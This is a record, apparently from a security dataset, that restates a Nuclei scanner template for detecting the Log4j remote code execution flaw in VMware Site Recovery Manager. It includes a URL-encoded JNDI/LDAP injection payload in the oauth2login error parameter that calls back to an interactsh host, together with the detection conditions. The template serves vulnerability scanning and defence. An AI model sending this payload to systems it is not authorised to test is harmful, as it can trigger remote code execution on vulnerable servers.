# Slot: 4a94e3def25fef4a
## Domain
security/nuclei/critical

## Invariant
VMware Site Recovery Manager - Remote Code Execution (Apache Log4j)

## Context
tags: cve, cve2021, jndi, log4j, rce, oast, vmware, siterecovery, kev, vuln
cwe: CWE-77
provenance: nuclei-templates/http/vulnerabilities/other/vmware-siterecovery-log4j-rce.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/dr/authentication/oauth2/oauth2login?error=$%7Bjndi%3Aldap%3A%2F%2F$%7B%3A-{{rand1}}%7D$%7B%3A-{{rand2}}%7D.$%7BhostName%7D.uri.{{interactsh-url}}%7D']

## Gate
- word part=body values=['<title>Error - Site Recovery</title>'] cond=or
- word part=interactsh_protocol values=['dns'] cond=or
- regex part=interactsh_request values=['\\d{6}\\.([a-zA-Z0-9\\.\\-]+)\\.([a-z0-9]+)\\.([a-z0-9]+)\\.([a-z0-9]+)\\.\\w+'] cond=or

## Embedding
6fn79SD0+x727QwHCwcXCPkdEwEM/gbm8wYB/vXW8vIG+AoS+wILBP4L9/4H7BH+DgQS+fcKEewQF/QCCwzRA/n1Be/+D+4E+QL6CQMF+Avv9wHnBQQEIDQL/Qcc+NkDEv4Bf/EL7PsW9vDvGPwABRrzDu8MC/sF+QAh5hUPChcP+P77B/4BBQvn+/7uAv388Rv3AOvzBRb69/YFEAL+Bgjx/zkA2/kQBfXv8gDV9ff/C/sH8uT1EAwL9wX9+OTh8+sZA/35BvUiGAwI6/766u0P7f8O7uUFAikQC/EM/Yj9APvh/QjmDPEcAfHcAv8j9Nf6+/H+AQsRMv0Y9xISEs4HCgUWB/ry/APb/uz08BcBEgwAFRAC+fv6ABLx8+we9R/1JdXzJP//CPXd9P8I//UUAwYT9PcP/fkI7+MRBqP/CRP1DQXk9hL9BOwAFBoS6AXr+RIjBwgRAxUP//j7HxQS/vsHEvn1EPn5DfkG6Qzz8fH/BBUMCOztCA3+GP3n

## Metadata
- source: marked
- severity: critical
